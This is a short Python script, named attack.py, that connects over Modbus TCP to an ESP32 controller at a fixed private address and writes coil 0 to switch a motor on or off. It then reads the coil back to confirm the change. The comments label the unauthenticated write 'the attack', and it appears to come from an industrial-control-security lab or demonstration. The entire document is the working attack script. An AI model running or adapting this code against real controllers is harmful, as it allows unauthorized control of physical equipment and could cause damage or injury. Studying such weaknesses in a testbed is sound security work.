import sys
from pymodbus.client import ModbusTcpClient

ESP32_IP = "10.149.245.204"
MOTOR_COIL = 0

def main():
    if len(sys.argv) != 2 or sys.argv[1] not in ("on", "off"):
        print("Usage: python attack.py on|off")
        sys.exit(1)
    turn_on = sys.argv[1] == "on"

    client = ModbusTcpClient(ESP32_IP, port=502) # prepares a connection to the ESP32
    if not client.connect(): # opens the connection
        print(f"Could not connect to {ESP32_IP}:502")
        sys.exit(1)

    client.write_coil(MOTOR_COIL, turn_on) # the attack. it sends the command to change the state of coil 0.
    result = client.read_coils(MOTOR_COIL, count=1) # asks for the value of coil 0 back to confirm the change.
    print("Motor is now", "ON" if result.bits[0] else "OFF")

    client.close() # ends the connection

if __name__ == "__main__":
    main()
